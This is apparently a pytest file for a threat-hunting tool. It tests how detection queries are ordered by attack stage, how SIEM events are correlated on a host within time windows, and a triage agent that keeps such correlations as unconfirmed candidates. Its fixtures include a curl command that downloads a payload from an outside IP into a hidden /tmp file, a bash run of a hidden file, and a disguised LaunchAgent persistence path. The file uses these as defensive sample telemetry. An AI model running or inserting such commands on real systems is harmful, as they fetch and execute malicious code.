"""Tests for Correlated Attack-Sequence Sweeps & Composite Hunt Execution.

Verifies:
- Query stage classification and kill-chain ordering
- Deduplication of identical rule stems across dialect extensions
- Multi-stage entity and temporal correlation across time windows
- Correlations remain investigation candidates without confirming true positives
- End-to-end composite sweep execution via COUNT-FIRST safe gate
"""

from __future__ import annotations

from datetime import UTC, datetime, timedelta
from pathlib import Path

import pytest

from hecate_runner.execution.attack_sequence import (
    AttackStage,
    classify_query_stage,
    correlate_events_into_sequences,
    format_sequence_timeline,
    sort_and_group_queries,
)
from hecate_runner.execution.normalizer import NormalizedEvent, normalize_events
from hecate_runner.execution.safe_gate import SafeExecutionGate
from hecate_runner.execution.triage_agent import FindingTriageAgent
from hecate_runner.query_execution import MockQueryProvider

# --- 1. Query Stage Classification & Ordering --------------------------------


def test_classify_query_stage() -> None:
    assert classify_query_stage("dns_query__dns_lookup_of_domain.spl") == AttackStage.RECON_DELIVERY
    assert classify_query_stage("proxy__request_for_url.spl") == AttackStage.RECON_DELIVERY
    assert (
        classify_query_stage("webserver__cve_2024_3400_exploit.spl") == AttackStage.INITIAL_ACCESS
    )
    assert classify_query_stage("process_creation__curl_download.spl") == AttackStage.EXECUTION
    assert classify_query_stage("process_creation__bash_script.spl") == AttackStage.EXECUTION
    assert (
        classify_query_stage("file_event__launchagent_persistence.spl")
        == AttackStage.PERSISTENCE_EVASION
    )
    assert (
        classify_query_stage("network_connection__c2_beacon.spl") == AttackStage.COMMAND_AND_CONTROL
    )
    assert (
        classify_query_stage("process_creation__whoami_discovery.spl")
        == AttackStage.DISCOVERY_CREDENTIALS
    )


def test_sort_and_group_queries_progression(tmp_path: Path) -> None:
    queries_dir = tmp_path / "queries"
    queries_dir.mkdir()

    # Create queries out of order
    f_persist = queries_dir / "file_event__persistence.spl"
    f_persist.write_text("TargetFilename=*.plist")

    f_dns = queries_dir / "dns_query__delivery.spl"
    f_dns.write_text("QueryName=bad.com")

    f_exec = queries_dir / "process_creation__run.spl"
    f_exec.write_text("Image=/bin/bash")

    f_c2 = queries_dir / "network_connection__beacon.spl"
    f_c2.write_text("DestinationPort=443")

    # Duplicate rule in different dialect (should be deduplicated by stem)
    f_exec_kql = queries_dir / "process_creation__run.kql"
    f_exec_kql.write_text("DeviceProcessEvents")

    grouped = sort_and_group_queries([f_persist, f_dns, f_exec, f_c2, f_exec_kql])

    # Should deduplicate process_creation__run
    assert len(grouped) == 4

    # Ordering must strictly follow attack progression:
    # 1. Recon/Delivery (dns) -> 2. Execution -> 3. Persistence -> 4. C2
    stages_order = [g["stage"] for g in grouped]
    assert stages_order == [
        AttackStage.RECON_DELIVERY.value,
        AttackStage.EXECUTION.value,
        AttackStage.PERSISTENCE_EVASION.value,
        AttackStage.COMMAND_AND_CONTROL.value,
    ]


# --- 2. Temporal and Entity Correlation ---------------------------------------


def test_correlate_attack_sequence_remains_candidate() -> None:
    """Events spanning 3 distinct attack stages on the same host within 120s."""
    t0 = datetime(2026, 11, 15, 23, 0, 0, tzinfo=UTC)
    t1 = t0 + timedelta(seconds=15)
    t2 = t0 + timedelta(seconds=45)

    events = [
        NormalizedEvent(
            event_id="evt-dns-1",
            hunt_id="H-0038",
            target_siem="splunk",
            timestamp=t0.isoformat(),
            host="victim-macbook-pro",
            user="developer",
            stage=AttackStage.RECON_DELIVERY.value,
            query_file="dns_query__delivery.spl",
            raw_data={"QueryName": "profitnow.io"},
        ),
        NormalizedEvent(
            event_id="evt-proc-1",
            hunt_id="H-0038",
            target_siem="splunk",
            timestamp=t1.isoformat(),
            host="victim-macbook-pro",
            user="developer",
            process_name="/usr/bin/curl",
            command_line="curl -s http://193.29.224.151/payload -o /tmp/.loader",
            stage=AttackStage.EXECUTION.value,
            query_file="process_creation__curl.spl",
        ),
        NormalizedEvent(
            event_id="evt-file-1",
            hunt_id="H-0038",
            target_siem="splunk",
            timestamp=t2.isoformat(),
            host="victim-macbook-pro",
            user="developer",
            file_path="/Users/developer/Library/LaunchAgents/com.apple.bad.plist",
            stage=AttackStage.PERSISTENCE_EVASION.value,
            query_file="file_event__launchagent.spl",
        ),
    ]

    sequences = correlate_events_into_sequences(events, max_window_sec=3600)
    assert len(sequences) == 1

    seq = sequences[0]
    assert not seq.is_confirmed_sequence
    assert seq.entity_type == "host"
    assert seq.entity_value == "victim-macbook-pro"
    assert seq.distinct_stages_count == 3
    assert seq.total_span_seconds == 45.0
    assert seq.confidence_boost == 0.0

    # Check ASCII timeline formatting
    timeline = format_sequence_timeline(seq)
    assert "Candidate event correlation on host 'victim-macbook-pro'" in timeline
    assert "causality and malicious intent unverified" in timeline
    assert "Recon & Delivery" in timeline
    assert "Process Execution & Tool Transfer" in timeline
    assert "Persistence & Defense Evasion" in timeline


def test_correlate_skips_admin_users_case_insensitively_and_ipv6_loopback() -> None:
    t0 = datetime(2026, 1, 1, tzinfo=UTC)
    admin_events = [
        NormalizedEvent(
            event_id="1",
            hunt_id="H-0038",
            target_siem="splunk",
            timestamp=t0.isoformat(),
            user="Administrator",
            stage=AttackStage.EXECUTION.value,
        ),
        NormalizedEvent(
            event_id="2",
            hunt_id="H-0038",
            target_siem="splunk",
            timestamp=(t0 + timedelta(seconds=5)).isoformat(),
            user="Administrator",
            stage=AttackStage.COMMAND_AND_CONTROL.value,
        ),
    ]
    assert correlate_events_into_sequences(admin_events) == []

    for user in ("NT AUTHORITY\\SYSTEM", "LOCAL SERVICE", "LocalSystem"):
        machine_events = [
            NormalizedEvent(
                event_id="1",
                hunt_id="H-0038",
                target_siem="splunk",
                timestamp=t0.isoformat(),
                user=user,
                stage=AttackStage.EXECUTION.value,
            ),
            NormalizedEvent(
                event_id="2",
                hunt_id="H-0038",
                target_siem="splunk",
                timestamp=(t0 + timedelta(seconds=5)).isoformat(),
                user=user,
                stage=AttackStage.COMMAND_AND_CONTROL.value,
            ),
        ]
        assert correlate_events_into_sequences(machine_events) == []

    loopback_events = [
        NormalizedEvent(
            event_id="1",
            hunt_id="H-0038",
            target_siem="splunk",
            timestamp=t0.isoformat(),
            ip="::1",
            stage=AttackStage.EXECUTION.value,
        ),
        NormalizedEvent(
            event_id="2",
            hunt_id="H-0038",
            target_siem="splunk",
            timestamp=(t0 + timedelta(seconds=5)).isoformat(),
            ip="::1",
            stage=AttackStage.COMMAND_AND_CONTROL.value,
        ),
    ]
    assert correlate_events_into_sequences(loopback_events) == []


def test_correlate_mixed_parseable_and_bad_timestamps_does_not_crash() -> None:
    """Unparseable timestamps must not raise naive/aware comparison errors."""
    events = [
        NormalizedEvent(
            event_id="evt-1",
            hunt_id="H-0038",
            target_siem="splunk",
            timestamp="2026-11-15T22:00:00Z",
            host="victim-macbook-pro",
            stage=AttackStage.EXECUTION.value,
            query_file="process_creation__curl.spl",
        ),
        NormalizedEvent(
            event_id="evt-2",
            hunt_id="H-0038",
            target_siem="splunk",
            timestamp="not-a-date",
            host="victim-macbook-pro",
            stage=AttackStage.COMMAND_AND_CONTROL.value,
            query_file="network_connection__c2.spl",
        ),
        NormalizedEvent(
            event_id="evt-3",
            hunt_id="H-0038",
            target_siem="splunk",
            timestamp="1700000000",
            host="victim-macbook-pro",
            stage=AttackStage.PERSISTENCE_EVASION.value,
            query_file="file_event__launchagent.spl",
        ),
    ]
    sequences = correlate_events_into_sequences(events, max_window_sec=10**9)
    assert sequences
    assert not sequences[0].is_confirmed_sequence
    assert {step.event_id for step in sequences[0].steps} == {"evt-1", "evt-3"}


def test_correlate_attack_sequence_isolated_single_stage() -> None:
    """Multiple events of the SAME stage do not form a multi-stage sequence."""
    t0 = datetime(2026, 11, 15, 23, 0, 0, tzinfo=UTC)
    events = [
        NormalizedEvent(
            event_id="evt-1",
            hunt_id="H-0038",
            target_siem="splunk",
            timestamp=t0.isoformat(),
            host="victim-macbook-pro",
            user="developer",
            stage=AttackStage.RECON_DELIVERY.value,
            query_file="dns_query__1.spl",
        ),
        NormalizedEvent(
            event_id="evt-2",
            hunt_id="H-0038",
            target_siem="splunk",
            timestamp=(t0 + timedelta(seconds=10)).isoformat(),
            host="victim-macbook-pro",
            user="developer",
            stage=AttackStage.RECON_DELIVERY.value,
            query_file="dns_query__2.spl",
        ),
    ]

    sequences = correlate_events_into_sequences(events, max_window_sec=3600)
    assert len(sequences) == 0


def test_correlate_attack_sequence_different_hosts_not_mixed() -> None:
    """Events occurring on different hosts are not conflated."""
    t0 = datetime(2026, 11, 15, 23, 0, 0, tzinfo=UTC)
    events = [
        NormalizedEvent(
            event_id="evt-1",
            hunt_id="H-0038",
            target_siem="splunk",
            timestamp=t0.isoformat(),
            host="host-alpha",
            stage=AttackStage.RECON_DELIVERY.value,
        ),
        NormalizedEvent(
            event_id="evt-2",
            hunt_id="H-0038",
            target_siem="splunk",
            timestamp=(t0 + timedelta(seconds=10)).isoformat(),
            host="host-beta",
            stage=AttackStage.EXECUTION.value,
        ),
    ]

    sequences = correlate_events_into_sequences(events, max_window_sec=3600)
    assert len(sequences) == 0


# --- 3. Triage Agent Candidate Assessment ------------------------------------


def test_triage_agent_does_not_confirm_correlated_stage_labels() -> None:
    """Even a plausible three-stage story requires independent verification."""
    t0 = datetime(2026, 11, 15, 23, 0, 0, tzinfo=UTC)
    events = [
        NormalizedEvent(
            event_id="evt-dns-1",
            hunt_id="H-0038",
            target_siem="splunk",
            timestamp=t0.isoformat(),
            host="victim-macbook-pro",
            user="developer",
            stage=AttackStage.RECON_DELIVERY.value,
            query_file="dns_query.spl",
            raw_data={"QueryName": "profitnow.io"},
        ),
        NormalizedEvent(
            event_id="evt-proc-1",
            hunt_id="H-0038",
            target_siem="splunk",
            timestamp=(t0 + timedelta(seconds=20)).isoformat(),
            host="victim-macbook-pro",
            user="developer",
            process_name="/bin/bash",
            command_line="bash /tmp/.UlaccK",
            stage=AttackStage.EXECUTION.value,
            query_file="process_creation.spl",
        ),
        NormalizedEvent(
            event_id="evt-file-1",
            hunt_id="H-0038",
            target_siem="splunk",
            timestamp=(t0 + timedelta(seconds=35)).isoformat(),
            host="victim-macbook-pro",
            user="developer",
            file_path="/Users/developer/Library/LaunchAgents/com.apple.softwareupdated.plist",
            stage=AttackStage.PERSISTENCE_EVASION.value,
            query_file="file_event.spl",
        ),
    ]

    agent = FindingTriageAgent()
    entities = {
        "hosts": ["victim-macbook-pro"],
        "users": ["developer"],
        "processes": ["/bin/bash"],
        "parent_processes": [],
        "ips": [],
        "hashes": [],
        "domains": ["profitnow.io"],
    }

    report = agent._evaluate_heuristics(
        hunt_id="H-0038",
        sweep_id="SWEEP-TEST-1",
        target_siem="splunk",
        events=events,
        entities=entities,
        hypothesis="Adversaries use ClickFix to execute Terminal commands and drain cryptocurrency",
        known_techniques=["T1071.004", "T1059.004", "T1543.001"],
    )

    assert report.verdict == "suspicious"
    assert report.confidence == 0.70
    assert report.recommended_action == "pivot"
    assert "Candidate event correlation on host 'victim-macbook-pro'" in report.summary
    assert "Co-occurrence does not establish" in report.rationale
    assert report.assessment_source == "correlated_event_candidate"


def _correlation_event(number: int, seconds: int, **changes: str) -> NormalizedEvent:
    fields = {
        "event_id": f"event-{number}",
        "hunt_id": "H-0001",
        "target_siem": "splunk",
        "host": "shared-host",
        "timestamp": (datetime(2026, 12, 1, tzinfo=UTC) + timedelta(seconds=seconds)).isoformat(),
        "query_file": "process_creation__normal.spl",
    }
    fields.update(changes)
    return NormalizedEvent(**fields)


@pytest.mark.parametrize("stage_count", [2, 3])
def test_unrelated_events_never_become_true_positives(stage_count: int) -> None:
    """Filename categories and a shared host cannot establish an attack."""
    files = ["process_creation__normal.spl", "file_event__normal.spl", "dns_query__normal.spl"]
    events = [
        _correlation_event(i, i * 10, query_file=files[i], user=f"unrelated-user-{i}")
        for i in range(stage_count)
    ]
    report = FindingTriageAgent()._evaluate_heuristics(
        hunt_id="H-0001",
        sweep_id="test-sweep",
        target_siem="splunk",
        events=events,
        entities={},
        hypothesis="Unverified hypothesis",
        known_techniques=[],
    )
    assert report.verdict == "suspicious"
    assert report.confidence == 0.70
    assert report.recommended_action == "pivot"
    assert "Stage labels may be inferred from query filenames" in report.rationale
    assert report.technique_matches == []


@pytest.mark.parametrize("timestamp", ["", "not-a-date", "nan", "999999999999999999999"])
def test_invalid_timestamps_cannot_supply_a_second_stage(timestamp: str) -> None:
    events = [
        _correlation_event(1, 0),
        _correlation_event(2, 10, timestamp=timestamp, query_file="file_event__normal.spl"),
    ]
    assert correlate_events_into_sequences(events) == []


def test_missing_source_times_are_not_replaced_with_processing_time() -> None:
    events = normalize_events(
        [
            {"host": "shared-host", "_hecate_query_file": "process_creation__normal.spl"},
            {"host": "shared-host", "_hecate_query_file": "file_event__normal.spl"},
        ],
        target_siem="splunk",
        hunt_id="H-0001",
    )
    assert all(event.timestamp == "" for event in events)
    assert correlate_events_into_sequences(events) == []


def test_old_event_does_not_mask_a_later_valid_window() -> None:
    events = [
        _correlation_event(0, 0),
        _correlation_event(1, 7200),
        _correlation_event(2, 7230, query_file="file_event__normal.spl"),
    ]
    candidates = correlate_events_into_sequences(list(reversed(events)), max_window_sec=60)
    assert len(candidates) == 1
    assert [step.event_id for step in candidates[0].steps] == ["event-1", "event-2"]
    assert candidates[0].total_span_seconds == 30
    assert not candidates[0].is_confirmed_sequence


@pytest.mark.parametrize("gap, expected", [(60, 1), (61, 0)])
def test_correlation_window_boundary(gap: int, expected: int) -> None:
    events = [
        _correlation_event(1, 0),
        _correlation_event(2, gap, query_file="file_event__normal.spl"),
    ]
    assert len(correlate_events_into_sequences(events, max_window_sec=60)) == expected


@pytest.mark.parametrize("scope", [{"hunt_id": "H-0002"}, {"target_siem": "elastic"}])
def test_same_host_in_different_hunts_or_backends_is_not_correlated(scope: dict[str, str]) -> None:
    events = [
        _correlation_event(1, 0),
        _correlation_event(2, 10, query_file="file_event__normal.spl", **scope),
    ]
    assert correlate_events_into_sequences(events) == []


def test_duplicate_event_cannot_supply_a_second_stage() -> None:
    events = [
        _correlation_event(1, 0),
        _correlation_event(1, 0, query_file="file_event__normal.spl"),
    ]
    assert correlate_events_into_sequences(events) == []


def test_duplicate_raw_observation_with_generated_ids_cannot_supply_a_second_stage() -> None:
    events = [
        _correlation_event(1, 0),
        _correlation_event(2, 0, query_file="file_event__normal.spl"),
    ]
    for event in events:
        event.raw_data = {
            "_time": event.timestamp,
            "host": event.host,
            "Image": "/usr/bin/true",
            "_hecate_query_file": event.query_file,
        }
    assert correlate_events_into_sequences(events) == []


def test_timezone_offsets_and_epoch_seconds_share_a_real_window() -> None:
    events = [
        _correlation_event(1, 0, timestamp="2026-12-01T01:00:00+01:00"),
        _correlation_event(2, 0, timestamp="1796083230", query_file="file_event__normal.spl"),
    ]
    candidates = correlate_events_into_sequences(events, max_window_sec=60)
    assert len(candidates) == 1
    assert candidates[0].total_span_seconds == 30


# --- 4. Composite Sweep SafeExecutionGate --------------------------------------


def test_safe_execution_gate_composite_sweep() -> None:
    """SafeExecutionGate evaluates each stage through COUNT-FIRST and tags metadata."""
    # Mock responses for 3 stages: [count=1, raw=1, count=1, raw=1, count=0 (clean)]
    mock_provider = MockQueryProvider(responses=[1, 1, 1, 1, 0])
    gate = SafeExecutionGate(mock_provider, max_auto_fetch=200)

    composite_queries = [
        {
            "query_file": "dns_query__delivery.spl",
            "query_text": 'QueryName="profitnow.io"',
            "stage": AttackStage.RECON_DELIVERY.value,
            "stage_label": AttackStage.RECON_DELIVERY.label,
        },
        {
            "query_file": "process_creation__curl.spl",
            "query_text": 'Image="*/curl"',
            "stage": AttackStage.EXECUTION.value,
            "stage_label": AttackStage.EXECUTION.label,
        },
        {
            "query_file": "file_event__persistence.spl",
            "query_text": 'TargetFilename="*.plist"',
            "stage": AttackStage.PERSISTENCE_EVASION.value,
            "stage_label": AttackStage.PERSISTENCE_EVASION.label,
        },
    ]

    result = gate.execute_composite_sweep(
        hunt_id="H-0038",
        target="splunk",
        composite_queries=composite_queries,
        time_range_days=1,
    )

    assert result.ok
    assert result.outcome == "hits_detected"
    assert result.matched_count == 2
    assert len(result.events) == 2

    # Verify stage tagging on retrieved events
    stage_tags = [ev.get("_hecate_stage") for ev in result.events]
    assert AttackStage.RECON_DELIVERY.value in stage_tags
    assert AttackStage.EXECUTION.value in stage_tags
